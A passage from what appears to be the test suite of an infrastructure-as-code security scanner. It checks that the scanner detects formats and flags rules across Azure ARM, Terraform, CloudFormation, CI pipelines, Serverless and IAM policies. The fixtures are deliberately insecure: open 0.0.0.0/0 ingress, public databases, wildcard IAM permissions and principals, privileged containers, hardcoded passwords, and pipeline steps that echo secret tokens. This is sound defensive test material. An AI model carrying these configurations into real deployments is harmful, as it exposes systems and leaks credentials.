      "type": "Microsoft.Sql/servers",
      "apiVersion": "2021-11-01",
      "name": "db",
      "properties": {
        "publicNetworkAccess": "Enabled"
      }
    },
    {
      "type": "Microsoft.Network/networkSecurityGroups",
      "apiVersion": "2023-05-01",
      "name": "nsg",
      "properties": {
        "securityRules": [
          {
            "properties": {
              "direction": "Inbound",
              "sourceAddressPrefixes": ["0.0.0.0/0"]
            }
          }
        ]
      }
    }
  ]
}
`,
    );
    assert.equal(arm.format, "arm");
    assert.ok(arm.warnings.includes(azureWarning));
    assert.equal(
      arm.findings.find((finding) => finding.ruleId === "AZ002")?.title,
      "Database or storage allows public network access",
    );
    assert.equal(
      arm.findings.find((finding) => finding.ruleId === "AZ001")?.title,
      "Broad network exposure",
    );
    const byVersion = scanIac(
      `{
  "contentVersion": "1.0.0.0",
  "resources": [
    {
      "type": "Microsoft.Storage/storageAccounts",
      "apiVersion": "2023-01-01",
      "name": "store",
      "properties": { "publicNetworkAccess": true }
    }
  ]
}
`,
      { format: "arm" },
    );
    assert.equal(byVersion.format, "arm");
    assert.equal(byVersion.findings.some((finding) => finding.ruleId === "AZ002"), true);
    const terraform = scanIac(
      `{
  "resource": {
    "aws_s3_bucket": {
      "example": { "bucket": "example" }
    }
  }
}
`,
    );
    assert.equal(terraform.format, "terraform");
    const cloudformation = scanIac(
      `{
  "AWSTemplateFormatVersion": "2010-09-09",
  "Resources": {
    "Bucket": { "Type": "AWS::S3::Bucket", "Properties": {} }
  }
}
`,
    );
    assert.equal(cloudformation.format, "cloudformation");
  });
});

describe("pipeline, module, and tfvars scanning", () => {
  const pipelineWarning =
    "The pipeline is not executed. Only literal text outside comments is checked.";

  it("scans GitLab CI, Azure Pipelines, and Cloud Build without stealing other formats", () => {
    const gitlab = scanIac(`stages:
  - test
image: nginx:latest
# privileged: true
test_job:
  stage: test
  image: node:20
  script:
    - echo hello
    - echo $CI_JOB_TOKEN
    - echo "\${secrets.TOKEN}"
  services:
    - name: nginx
privileged: true
`);
    assert.equal(gitlab.format, "gitlab");
    assert.ok(gitlab.warnings.includes(pipelineWarning));
    assert.equal(
      gitlab.findings.filter((finding) => finding.ruleId === "PIPE001").length,
      1,
    );
    assert.equal(
      gitlab.findings.find((finding) => finding.ruleId === "PIPE001")?.title,
      "Unpinned container image",
    );
    assert.equal(
      gitlab.findings.find((finding) => finding.ruleId === "PIPE001")?.severity,
      "medium",
    );
    assert.equal(
      gitlab.findings.filter((finding) => finding.ruleId === "PIPE002").length,
      1,
    );
    assert.equal(
      gitlab.findings.find((finding) => finding.ruleId === "PIPE002")?.title,
      "Pipeline prints a secret",
    );
    assert.equal(
      gitlab.findings.find((finding) => finding.ruleId === "PIPE002")?.severity,
      "high",
    );
    assert.equal(
      gitlab.findings.find((finding) => finding.ruleId === "PIPE003")?.title,
      "Elevated container privileges",
    );
    assert.equal(
      gitlab.findings.find((finding) => finding.ruleId === "PIPE003")?.severity,
      "critical",
    );

    const clearGitlab = scanIac(
      "stages:\n  - test\nimage: node:20\njob:\n  script:\n    - echo hello\n",
      { format: "gitlab" },
    );
    assert.equal(clearGitlab.format, "gitlab");
    assert.equal(
      clearGitlab.findings.filter((finding) => finding.ruleId.startsWith("PIPE")).length,
      0,
    );

    const azure = scanIac(`trigger:
  - main
pool:
  vmImage: ubuntu-latest
steps:
  - script: echo hello
  - bash: echo $(secretValue)
    privileged: true
container:
  image: nginx:latest
`);
    assert.equal(azure.format, "azure-pipelines");
    assert.ok(azure.warnings.includes(pipelineWarning));
    assert.equal(azure.findings.some((finding) => finding.ruleId === "PIPE001"), true);
    assert.equal(azure.findings.some((finding) => finding.ruleId === "PIPE002"), true);
    assert.equal(azure.findings.some((finding) => finding.ruleId === "PIPE003"), true);
    const clearAzure = scanIac(
      "pool:\n  vmImage: ubuntu-latest\nsteps:\n  - script: echo hello\n",
      { format: "azure-pipelines" },
    );
    assert.equal(clearAzure.findings.some((finding) => finding.title === "Pipeline prints a secret"), false);
    assert.equal(clearAzure.findings.some((finding) => finding.title === "Unpinned container image"), false);

    const cloudBuild = scanIac(`steps:
  - name: nginx:latest
    args: ['-c', 'echo $TOKEN']
  - name: node:20
    args: ['echo', 'hello']
# privileged: true
`);
    assert.equal(cloudBuild.format, "cloudbuild");
    assert.ok(cloudBuild.warnings.includes(pipelineWarning));
    assert.equal(
      cloudBuild.findings.filter((finding) => finding.ruleId === "PIPE001").length,
      1,
    );
    assert.equal(
      cloudBuild.findings.filter((finding) => finding.ruleId === "PIPE002").length,
      1,
    );
    assert.equal(cloudBuild.findings.some((finding) => finding.ruleId === "PIPE003"), false);

    const github = scanIac(`on: push
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo hello
`);
    assert.equal(github.format, "github");

    const compose = scanIac("services:\n  web:\n    image: nginx:latest\n");
    assert.equal(compose.format, "compose");
    const kubernetes = scanIac(
      "apiVersion: v1\nkind: Pod\nspec:\n  containers:\n    - name: web\n      image: nginx:latest\n",
    );
    assert.equal(kubernetes.format, "kubernetes");
    const helm = scanIac("apiVersion: v1\nkind: Pod\nmetadata:\n  name: {{ .Release.Name }}\n");
    assert.equal(helm.format, "helm");
    const ansible = scanIac("hosts: all\ntasks:\n  - name: ping\n    ping:\n");
    assert.equal(ansible.format, "ansible");
  });

  it("scans Terraform module arguments without loading the module", () => {
    const scan = scanIac(`module "edge" {
  source = "./modules/edge"
  cidr = "0.0.0.0/0"
  publicly_accessible = true
  egress = "0.0.0.0/0"
  destination = "::/0"
  ipv6_egress = "::/0"
}
module "clear" {
  source = "./modules/clear"
  # cidr = "0.0.0.0/0"
  cidr = "10.0.0.0/24"
}
`);
    assert.equal(scan.format, "terraform");
    assert.ok(scan.warnings.some((warning) => warning.includes("module body was not loaded")));
    assert.equal(scan.findings.filter((finding) => finding.ruleId === "NET001").length, 1);
    assert.equal(
      scan.findings.find((finding) => finding.ruleId === "NET001")?.title,
      "Broad network exposure",
    );
    assert.equal(scan.findings.filter((finding) => finding.ruleId === "DB001").length, 1);
    assert.equal(
      scan.findings.find((finding) => finding.ruleId === "DB001")?.title,
      "Database publicly accessible",
    );
  });

  it("scans tfvars assignments and Terraform variable defaults", () => {
    const tfvars = scanIac(`cidr = "0.0.0.0/0"
egress = "::/0"
publicly_accessible = true
password = "hunter2"
token = var.token
empty = ""
environment = "prod"
# api_key = "hidden"
ok = "10.0.0.0/24"
`);
    assert.equal(tfvars.format, "tfvars");
    assert.equal(tfvars.findings.filter((finding) => finding.ruleId === "NET001").length, 1);
    assert.equal(tfvars.findings.filter((finding) => finding.ruleId === "DB001").length, 1);
    assert.equal(tfvars.findings.filter((finding) => finding.ruleId === "TF001").length, 1);
    assert.equal(
      tfvars.findings.find((finding) => finding.ruleId === "TF001")?.title,
      "Secret assigned in a Terraform variable",
    );
    const requested = scanIac('environment = "prod"\n', { format: "tfvars" });
    assert.equal(requested.format, "tfvars");
    assert.equal(requested.findings.length, 0);

    const variables = scanIac(`variable "password" {
  default = "hunter2"
}
variable "cidr" {
  default = "0.0.0.0/0"
}
variable "ok" {
  default = "10.0.0.0/24"
}
variable "ref" {
  default = var.password
}
variable "empty" {
  default = ""
}
variable "environment" {
  default = "prod"
}
variable "egress" {
  default = "::/0"
}
`);
    assert.equal(variables.format, "terraform");
    assert.equal(variables.findings.filter((finding) => finding.ruleId === "TF001").length, 1);
    assert.equal(variables.findings.filter((finding) => finding.ruleId === "NET001").length, 1);
    assert.equal(variables.findings.some((finding) => finding.ruleId === "DB001"), false);
  });
});

describe("Terraform locals, Serverless Framework, and IAM policies", () => {
  it("scans Terraform locals without evaluating expressions", () => {
    const scan = scanIac(`locals {
  cidr = "0.0.0.0/0"
  destination = "::/0"
  egress = "0.0.0.0/0"
  ipv6_egress = "::/0"
  publicly_accessible = true
  password = "hunter2"
  token = var.password
  environment = "prod"
  ok = "10.0.0.0/24"
}
# cidr = "0.0.0.0/0"
`);
    assert.equal(scan.format, "terraform");
    assert.equal(scan.findings.filter((finding) => finding.ruleId === "NET001").length, 1);
    assert.equal(
      scan.findings.find((finding) => finding.ruleId === "NET001")?.title,
      "Broad network exposure",
    );
    assert.equal(scan.findings.filter((finding) => finding.ruleId === "DB001").length, 1);
    assert.equal(
      scan.findings.find((finding) => finding.ruleId === "DB001")?.title,
      "Database publicly accessible",
    );
    assert.equal(scan.findings.filter((finding) => finding.ruleId === "TF002").length, 1);
    assert.equal(
      scan.findings.find((finding) => finding.ruleId === "TF002")?.title,
      "Secret assigned in a Terraform local",
    );
    assert.equal(
      scan.warnings.filter((warning) => warning.includes("expressions are not evaluated")).length,
      1,
    );

    const clear = scanIac(`locals {
  cidr = "10.0.0.0/24"
  environment = "prod"
  password = var.password
}
# 0.0.0.0/0
`);
    assert.equal(clear.findings.length, 0);
    assert.equal(
      clear.warnings.filter((warning) => warning.includes("expressions are not evaluated")).length,
      1,
    );
  });

  it("scans Serverless Framework IAM and environment literals", () => {
    const scan = scanIac(`service: billing
provider:
  name: aws
  runtime: nodejs20.x
  iamRoleStatements:
    - Effect: Allow
      Action: '*'
      Resource: '*'
    - Effect: Deny
      Action: '*'
      Resource: '*'
  environment:
    TOKEN: \${env:TOKEN}
    password: hunter2
    # api_key: hidden
functions:
  charge:
    handler: handler.charge
    environment:
      api_key: \${self:custom.x}
      secret: ""
plugins:
  - serverless-offline
`);
    assert.equal(scan.format, "serverless");
    assert.equal(scan.findings.filter((finding) => finding.ruleId === "IAM001").length, 1);
    assert.equal(
      scan.findings.find((finding) => finding.ruleId === "IAM001")?.title,
      "Wildcard permission detected",
    );
    assert.equal(scan.findings.filter((finding) => finding.ruleId === "SLS001").length, 1);
    assert.equal(
      scan.findings.find((finding) => finding.ruleId === "SLS001")?.title,
      "Secret assigned in serverless environment",
    );
    assert.ok(scan.warnings.some((warning) => warning.includes("not executed")));
    assert.ok(
      scan.warnings.some((warning) =>
        warning.includes("Other condition operators are not evaluated"),
      ),
    );

    const roleStatements = scanIac(`service: billing
provider:
  name: aws
  iam:
    role:
      statements:
        - Action:
            - '*'
          Resource: '*'
functions:
  hello:
    handler: handler.hello
`, { format: "serverless" });
    assert.equal(roleStatements.format, "serverless");
    assert.equal(roleStatements.findings.filter((finding) => finding.ruleId === "IAM001").length, 1);

    const specific = scanIac(`service: billing
provider:
  name: aws
  iam:
    statements:
      - Effect: Allow
        Action:
          - s3:GetObject
        Resource: '*'
functions:
  hello:
    handler: handler.hello
    environment:
      NAME: web
`);
    assert.equal(specific.format, "serverless");
    assert.equal(specific.findings.length, 0);
  });

  it("keeps nearby formats from being classified as Serverless or IAM", () => {
    const github = scanIac(`on: push
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo ok
`);
    assert.equal(github.format, "github");

    const compose = scanIac(`services:
  web:
    image: nginx:1.27
`);
    assert.equal(compose.format, "compose");

    const kubernetes = scanIac(`apiVersion: v1
kind: Pod
spec:
  containers:
    - name: web
      image: nginx:1.27
`);
    assert.equal(kubernetes.format, "kubernetes");

    const gitlab = scanIac(`image: node:20
test:
  script:
    - npm test
`);
    assert.equal(gitlab.format, "gitlab");

    const cloudBuild = scanIac(`steps:
  - name: gcr.io/cloud-builders/gcloud
    args: ['version']
`);
    assert.equal(cloudBuild.format, "cloudbuild");

    const serverlessWithScript = scanIac(`service: app
provider:
  name: aws
functions:
  job:
    handler: handler.main
    image: node:20
    script:
      - echo hi
`);
    assert.equal(serverlessWithScript.format, "serverless");
  });

  it("scans a standalone IAM policy and ignores deny or specific actions", () => {
    const scan = scanIac(`{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Action": "*",
      "Resource": "*"
    },
    {
      "Effect": "Deny",
      "Action": "*",
      "Resource": "*"
    },
    {
      "Effect": "Allow",
      "Action": ["s3:GetObject"],
      "Resource": "*"
    }
  ]
}`);
    assert.equal(scan.format, "iam");
    assert.equal(scan.findings.filter((finding) => finding.ruleId === "IAM001").length, 1);
    assert.equal(
      scan.findings.find((finding) => finding.ruleId === "IAM001")?.title,
      "Wildcard permission detected",
    );
    assert.ok(scan.warnings.some((warning) => warning.includes("not executed")));
    assert.ok(
      scan.warnings.some((warning) =>
        warning.includes("Other condition operators are not evaluated"),
      ),
    );

    const listOnly = scanIac(JSON.stringify({
      Version: "2012-10-17",
      Statement: [{ Action: ["*"], Resource: "*" }],
    }), { format: "iam" });
    assert.equal(listOnly.findings.filter((finding) => finding.ruleId === "IAM001").length, 1);

    const clear = scanIac(JSON.stringify({
      Version: "2012-10-17",
      Statement: [{ Effect: "Allow", Action: "s3:GetObject", Resource: "*" }],
    }));
    assert.equal(clear.format, "iam");
    assert.equal(clear.findings.length, 0);

    const cloudformation = scanIac(JSON.stringify({
      AWSTemplateFormatVersion: "2010-09-09",
      Resources: { Bucket: { Type: "AWS::S3::Bucket" } },
    }));
    assert.equal(cloudformation.format, "cloudformation");

    const terraform = scanIac(JSON.stringify({
      resource: { aws_s3_bucket: { logs: { bucket: "logs" } } },
    }));
    assert.equal(terraform.format, "terraform");
  });
});

describe("same-file references and open IAM source addresses", () => {
  it("resolves a same-file Terraform variable or local used as a CIDR", () => {
    const open = scanIac(`variable "cidr" {
  default = "0.0.0.0/0"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = [var.cidr]
  }
}
`);
    assert.equal(open.format, "terraform");
    assert.equal(
      open.findings.filter((finding) => finding.title === "Broad network exposure").length > 0,
      true,
    );
    assert.ok(
      open.findings.some(
        (finding) =>
          finding.ruleId === "NET001" && finding.location?.path.includes("cidr_blocks"),
      ),
    );
    assert.equal(
      open.warnings.filter((warning) => warning.includes("are resolved")).length,
      1,
    );

    const quoted = scanIac(`locals {
  cidr = "0.0.0.0/0"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = ["\${local.cidr}"]
  }
}
`);
    assert.ok(
      quoted.findings.some(
        (finding) =>
          finding.ruleId === "NET001" && finding.location?.path.includes("cidr_blocks"),
      ),
    );

    const clear = scanIac(`variable "cidr" {
  default = "10.0.0.0/24"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = [var.cidr]
  }
}
# cidr_blocks = [var.cidr]
# default = "0.0.0.0/0"
`);
    assert.equal(clear.findings.filter((finding) => finding.ruleId === "NET001").length, 0);

    const unknown = scanIac(`resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = [var.missing]
  }
}
`);
    assert.equal(unknown.findings.filter((finding) => finding.ruleId === "NET001").length, 0);

    const called = scanIac(`variable "cidr" {
  default = "10.0.0.0/16"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = [cidrsubnet(var.cidr, 8, 1)]
  }
}
`);
    assert.equal(called.findings.filter((finding) => finding.ruleId === "NET001").length, 0);
  });

  it("applies a resolved secret once and a resolved public database flag", () => {
    const secret = scanIac(`variable "password" {
  default = "hunter2"
}
resource "aws_db_instance" "db" {
  password = var.password
}
`);
    const secretFindings = secret.findings.filter(
      (finding) => finding.ruleId === "TF001" || finding.ruleId === "SEC001" || finding.ruleId === "TF002",
    );
    assert.equal(secretFindings.length, 1);
    assert.equal(secretFindings[0]?.title, "Secret assigned in a Terraform variable");

    const attribute = scanIac(`variable "db_pass" {
  default = "hunter2"
}
resource "aws_db_instance" "db" {
  password = var.db_pass
}
`);
    assert.equal(attribute.findings.filter((finding) => finding.ruleId === "SEC001").length, 1);
    assert.equal(
      attribute.findings.find((finding) => finding.ruleId === "SEC001")?.title,
      "Hardcoded credential-like value",
    );

    const database = scanIac(`variable "open" {
  default = true
}
resource "aws_db_instance" "db" {
  publicly_accessible = var.open
}
`);
    assert.equal(database.findings.filter((finding) => finding.ruleId === "DB001").length, 1);
    assert.equal(
      database.findings.find((finding) => finding.ruleId === "DB001")?.title,
      "Database publicly accessible",
    );
  });

  it("resolves a same-file CloudFormation parameter default", () => {
    const clear = scanIac(`AWSTemplateFormatVersion: "2010-09-09"
Parameters:
  Cidr:
    Type: String
    Default: 10.0.0.0/16
Resources:
  Sg:
    Type: AWS::EC2::SecurityGroup
    Properties:
      GroupDescription: web
      SecurityGroupIngress:
        - IpProtocol: tcp
          FromPort: 443
          ToPort: 443
          CidrIp:
            Ref: Cidr
`);
    assert.equal(clear.format, "cloudformation");
    assert.equal(clear.findings.filter((finding) => finding.ruleId === "NET001").length, 0);
    assert.equal(
      clear.warnings.filter((warning) => warning.includes("parameter defaults are resolved")).length,
      1,
    );

    const open = scanIac(JSON.stringify({
      AWSTemplateFormatVersion: "2010-09-09",
      Parameters: { Cidr: { Type: "String", Default: "0.0.0.0/0" } },
      Resources: {
        Sg: {
          Type: "AWS::EC2::SecurityGroup",
          Properties: {
            GroupDescription: "web",
            SecurityGroupIngress: [{ IpProtocol: "tcp", FromPort: 80, ToPort: 80, CidrIp: { Ref: "Cidr" } }],
          },
        },
      },
    }));
    assert.equal(
      open.findings.find((finding) => finding.ruleId === "NET001")?.title,
      "Broad network exposure",
    );

    const unsubstituted = scanIac(`AWSTemplateFormatVersion: "2010-09-09"
Parameters:
  Cidr:
    Type: String
  Missing:
    Type: String
Resources:
  Sg:
    Type: AWS::EC2::SecurityGroup
    Properties:
      GroupDescription: web
      SecurityGroupIngress:
        - IpProtocol: tcp
          FromPort: 80
          ToPort: 80
          CidrIp:
            Fn::Sub: "\${Cidr}"
        - IpProtocol: tcp
          FromPort: 443
          ToPort: 443
          CidrIp:
            Ref: Missing
`);
    assert.equal(unsubstituted.findings.filter((finding) => finding.ruleId === "NET001").length, 0);

    const secret = scanIac(`AWSTemplateFormatVersion: "2010-09-09"
Parameters:
  password:
    Type: String
    Default: hunter2
Resources:
  Bucket:
    Type: AWS::S3::Bucket
    Properties:
      Tags:
        - Key: name
          Value:
            Ref: password
`);
    assert.equal(secret.findings.filter((finding) => finding.ruleId === "SEC001").length, 1);
    assert.equal(
      secret.findings.find((finding) => finding.ruleId === "SEC001")?.title,
      "Hardcoded credential-like value",
    );
  });

  it("flags an IAM source address that allows every address", () => {
    const policy = scanIac(JSON.stringify({
      Version: "2012-10-17",
      Statement: [{
        Effect: "Allow",
        Action: "s3:GetObject",
        Resource: "*",
        Condition: { IpAddress: { "aws:SourceIp": "0.0.0.0/0" } },
      }],
    }));
    assert.equal(policy.format, "iam");
    assert.equal(policy.findings.filter((finding) => finding.ruleId === "NET001").length, 1);
    assert.equal(policy.findings[0]?.title, "Broad network exposure");
    assert.equal(policy.findings[0]?.severity, "high");
    assert.equal(policy.findings.filter((finding) => finding.ruleId === "IAM001").length, 0);

    for (const source of ["::/0", "*"]) {
      const scan = scanIac(JSON.stringify({
        Version: "2012-10-17",
        Statement: [{
          Effect: "Allow",
          Action: "s3:GetObject",
          Resource: "*",
          Condition: { IpAddress: { "aws:SourceIp": source } },
        }],
      }));
      assert.equal(scan.findings.filter((finding) => finding.ruleId === "NET001").length, 1, source);
    }

    const clear = scanIac(JSON.stringify({
      Version: "2012-10-17",
      Statement: [
        {
          Effect: "Allow",
          Action: "s3:GetObject",
          Resource: "*",
          Condition: { IpAddress: { "aws:SourceIp": "10.0.0.0/8" } },
        },
        {
          Effect: "Allow",
          Action: "s3:GetObject",
          Resource: "*",
          Condition: { IpAddress: { "aws:SourceIp": "203.0.113.4/32" } },
        },
        {
          Effect: "Deny",
          Action: "s3:GetObject",
          Resource: "*",
          Condition: { IpAddress: { "aws:SourceIp": "0.0.0.0/0" } },
        },
      ],
    }));
    assert.equal(clear.findings.length, 0);

    const serverless = scanIac(`service: billing
provider:
  name: aws
  iamRoleStatements:
    - Effect: Allow
      Action: s3:GetObject
      Resource: '*'
      Condition:
        IpAddress:
          aws:SourceIp: 0.0.0.0/0
    - Effect: Allow
      Action: s3:GetObject
      Resource: '*'
      Condition:
        IpAddress:
          aws:SourceIp: 10.0.0.0/8
    - Effect: Deny
      Action: '*'
      Resource: '*'
      Condition:
        IpAddress:
          aws:SourceIp: 0.0.0.0/0
functions:
  hello:
    handler: handler.hello
`);
    assert.equal(serverless.format, "serverless");
    assert.equal(serverless.findings.filter((finding) => finding.ruleId === "NET001").length, 1);
    assert.equal(
      serverless.findings.find((finding) => finding.ruleId === "NET001")?.title,
      "Broad network exposure",
    );
    assert.equal(serverless.findings.filter((finding) => finding.ruleId === "IAM001").length, 0);
  });
});

describe("bounded substitutions and inline allow policies", () => {
  it("resolves a simple Fn::Sub of known parameter defaults", () => {
    const open = scanIac(`AWSTemplateFormatVersion: "2010-09-09"
Parameters:
  Cidr:
    Type: String
    Default: 0.0.0.0/0
Resources:
  Sg:
    Type: AWS::EC2::SecurityGroup
    Properties:
      GroupDescription: web
      SecurityGroupIngress:
        - IpProtocol: tcp
          FromPort: 80
          ToPort: 80
          CidrIp:
            Fn::Sub: "\${Cidr}"
`);
    assert.equal(open.format, "cloudformation");
    const exposure = open.findings.filter((finding) => finding.ruleId === "NET001");
    assert.equal(exposure.length, 1);
    assert.equal(exposure[0]?.title, "Broad network exposure");
    assert.equal(exposure[0]?.severity, "high");

    const ipv6 = scanIac(JSON.stringify({
      AWSTemplateFormatVersion: "2010-09-09",
      Parameters: { Cidr: { Type: "String", Default: "::/0" } },
      Resources: {
        Sg: {
          Type: "AWS::EC2::SecurityGroup",
          Properties: {
            GroupDescription: "web",
            SecurityGroupIngress: [{
              IpProtocol: "tcp",
              FromPort: 80,
              ToPort: 80,
              CidrIpv6: { "Fn::Sub": "${Cidr}" },
            }],
          },
        },
      },
    }));
    assert.equal(ipv6.findings.filter((finding) => finding.ruleId === "NET001").length, 1);
  });

  it("leaves unknown Fn::Sub names and a missing Fn::FindInMap unresolved", () => {
    const region = scanIac(`AWSTemplateFormatVersion: "2010-09-09"
Parameters:
  Cidr:
    Type: String
    Default: 0.0.0.0/0
Resources:
  Sg:
    Type: AWS::EC2::SecurityGroup
    Properties:
      GroupDescription: web
      SecurityGroupIngress:
        - IpProtocol: tcp
          FromPort: 80
          ToPort: 80
          CidrIp:
            Fn::Sub: "\${AWS::Region}"
        - IpProtocol: tcp
          FromPort: 81
          ToPort: 81
          CidrIp:
            Fn::Sub: "\${AWS::AccountId}"
        - IpProtocol: tcp
          FromPort: 82
          ToPort: 82
          CidrIp:
            Fn::Sub: "\${Cidr}-\${AWS::Region}"
        - IpProtocol: tcp
          FromPort: 83
          ToPort: 83
          CidrIp:
            Fn::Join: ["/", ["0.0.0.0", { Ref: Missing }]]
        - IpProtocol: tcp
          FromPort: 84
          ToPort: 84
          CidrIp:
            Fn::FindInMap: [Net, Public, Cidr]
`);
    assert.equal(region.findings.filter((finding) => finding.ruleId === "NET001").length, 0);

    const commented = scanIac(`AWSTemplateFormatVersion: "2010-09-09"
# Fn::Sub: "\${Cidr}"
# CidrIp: 0.0.0.0/0
Resources:
  Sg:
    Type: AWS::EC2::SecurityGroup
    Properties:
      GroupDescription: web
`);
    assert.equal(commented.findings.filter((finding) => finding.ruleId === "NET001").length, 0);
  });

  it("resolves format and strings made only of known var and local literals", () => {
    const formatted = scanIac(`variable "cidr" {
  default = "0.0.0.0/0"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = [format("%s", var.cidr)]
  }
}
`);
    const formattedHits = formatted.findings.filter(
      (finding) => finding.ruleId === "NET001" && finding.location?.path.includes("cidr_blocks"),
    );
    assert.equal(formattedHits.length, 1);
    assert.equal(formattedHits[0]?.title, "Broad network exposure");

    const localFormatted = scanIac(`locals {
  cidr = "0.0.0.0/0"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = [format("%s", local.cidr)]
  }
}
`);
    assert.equal(
      localFormatted.findings.filter(
        (finding) => finding.ruleId === "NET001" && finding.location?.path.includes("cidr_blocks"),
      ).length,
      1,
    );

    const combined = scanIac(`variable "a" {
  default = "0.0.0.0"
}
variable "b" {
  default = "/0"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = ["\${var.a}\${var.b}"]
  }
}
`);
    assert.equal(
      combined.findings.filter(
        (finding) => finding.ruleId === "NET001" && finding.location?.path.includes("cidr_blocks"),
      ).length,
      1,
    );

    const ipv6 = scanIac(`locals {
  cidr = "::/0"
}
resource "aws_security_group" "web" {
  ingress {
    ipv6_cidr_blocks = [format("%s", local.cidr)]
  }
}
`);
    assert.equal(
      ipv6.findings.filter(
        (finding) => finding.ruleId === "NET001" && finding.location?.path.includes("ipv6_cidr_blocks"),
      ).length,
      1,
    );
  });

  it("keeps other functions and private format results clear", () => {
    const samples = [
      `variable "cidr" {
  default = "10.0.0.0/24"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = [format("%s", var.cidr)]
  }
}
`,
      `locals {
  cidr = "10.0.0.0/24"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = [format("%s", local.cidr)]
  }
}
`,
      `variable "cidr" {
  default = "0.0.0.0/0"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = [cidrsubnet(var.cidr, 8, 1)]
  }
}
`,
      `variable "cidr" {
  default = "0.0.0.0/0"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = [join("/", [var.cidr, var.missing])]
  }
}
`,
      `variable "cidr" {
  default = "0.0.0.0/0"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = [coalesce(var.cidr, "10.0.0.0/8")]
  }
}
`,
      `variable "a" {
  default = "0.0.0.0"
}
resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = ["\${var.a}\${var.missing}"]
  }
}
# cidr_blocks = [format("%s", var.cidr)]
# 0.0.0.0/0
`,
    ];
    for (const content of samples) {
      const scan = scanIac(content);
      assert.equal(
        scan.findings.filter(
          (finding) => finding.ruleId === "NET001" && finding.location?.path.includes("cidr_blocks"),
        ).length,
        0,
      );
    }
  });

  it("flags inline allow policies without taking a standalone IAM document", () => {
    const standalone = scanIac(`{
  "Version": "2012-10-17",
  "Statement": [{ "Effect": "Allow", "Action": "*", "Resource": "*" }]
}`);
    assert.equal(standalone.format, "iam");
    assert.equal(standalone.findings.filter((finding) => finding.ruleId === "IAM001").length, 1);
    assert.equal(standalone.findings[0]?.title, "Wildcard permission detected");

    const encoded = scanIac(`resource "aws_iam_policy" "open" {
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [{
      Effect = "Allow"
      Action = "*"
      Resource = "*"
    }]
  })
}
`);
    assert.equal(encoded.format, "terraform");
    assert.equal(encoded.findings.filter((finding) => finding.ruleId === "IAM001").length, 1);
    assert.equal(
      encoded.findings.find((finding) => finding.ruleId === "IAM001")?.title,
      "Wildcard permission detected",
    );
    assert.equal(encoded.findings.find((finding) => finding.ruleId === "IAM001")?.severity, "high");

    const omitted = scanIac(`resource "aws_iam_policy" "open" {
  policy = jsonencode({
    Statement = [{
      Action = ["*"]
      Resource = "*"
    }]
  })
}
`);
    assert.equal(omitted.findings.filter((finding) => finding.ruleId === "IAM001").length, 1);

    const heredoc = scanIac(`resource "aws_iam_role" "open" {
  assume_role_policy = <<-EOF
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": "*",
    "Action": "sts:AssumeRole"
  }]
}
EOF
}
`);
    assert.equal(heredoc.findings.filter((finding) => finding.ruleId === "IAM002").length, 1);
    assert.equal(heredoc.findings[0]?.title, "Policy allows any principal");
    assert.equal(heredoc.findings[0]?.severity, "high");
    assert.equal(heredoc.findings.filter((finding) => finding.ruleId === "IAM001").length, 0);

    const mapped = scanIac(`resource "aws_iam_policy" "open" {
  policy = jsonencode({
    Statement = [{
      Effect = "Allow"
      Principal = { AWS = "*" }
      Action = "s3:GetObject"
      Resource = "*"
    }]
  })
}
`);
    assert.equal(mapped.findings.filter((finding) => finding.ruleId === "IAM002").length, 1);
    assert.equal(mapped.findings.filter((finding) => finding.ruleId === "IAM001").length, 0);

    const cloudformation = scanIac(`AWSTemplateFormatVersion: "2010-09-09"
Resources:
  Policy:
    Type: AWS::IAM::Policy
    Properties:
      PolicyDocument:
        Statement:
          - Effect: Allow
            Principal:
              AWS: "*"
            Action: s3:GetObject
            Resource: "*"
`);
    assert.equal(cloudformation.format, "cloudformation");
    assert.equal(cloudformation.findings.filter((finding) => finding.ruleId === "IAM002").length, 1);
    assert.equal(
      cloudformation.findings.find((finding) => finding.ruleId === "IAM002")?.title,
      "Policy allows any principal",
    );
    assert.equal(cloudformation.findings.filter((finding) => finding.ruleId === "IAM001").length, 0);
  });

  it("keeps deny, specific principals, specific actions, and comments clear", () => {
    const clear = scanIac(`# Action = "*"
# Principal = "*"
resource "aws_iam_policy" "tight" {
  policy = jsonencode({
    Statement = [
      {
        Effect = "Deny"
        Action = "*"
        Principal = "*"
        Resource = "*"
      },
      {
        Effect = "Allow"
        Principal = { AWS = "arn:aws:iam::123456789012:root" }
        Action = "s3:GetObject"
        Resource = "*"
      }
    ]
  })
}
`);
    assert.equal(clear.findings.filter((finding) => finding.ruleId === "IAM001" || finding.ruleId === "IAM002").length, 0);

    const document = scanIac(`AWSTemplateFormatVersion: "2010-09-09"
# Principal: "*"
Resources:
  Policy:
    Type: AWS::IAM::Policy
    Properties:
      PolicyDocument:
        Statement:
          - Effect: Deny
            Action: "*"
            Principal: "*"
            Resource: "*"
          - Effect: Allow
            Principal:
              AWS: arn:aws:iam::123456789012:root
            Action: s3:GetObject
            Resource: "*"
`);
    assert.equal(document.findings.filter((finding) => finding.ruleId === "IAM001" || finding.ruleId === "IAM002").length, 0);
  });
});

describe("cross-file values, join, FindInMap, and package.json", () => {
  const bundle = (files: Record<string, string>) =>
    Object.entries(files)
      .map(([name, text]) => `----- skaleagents-file: ${name} -----\n${text}`)
      .join("\n");

  it("shares variable defaults across files in one submission", () => {
    const clear = scanIac(bundle({
      "variables.tf": `variable "cidr" {\n  default = "10.0.0.0/24"\n}\n`,
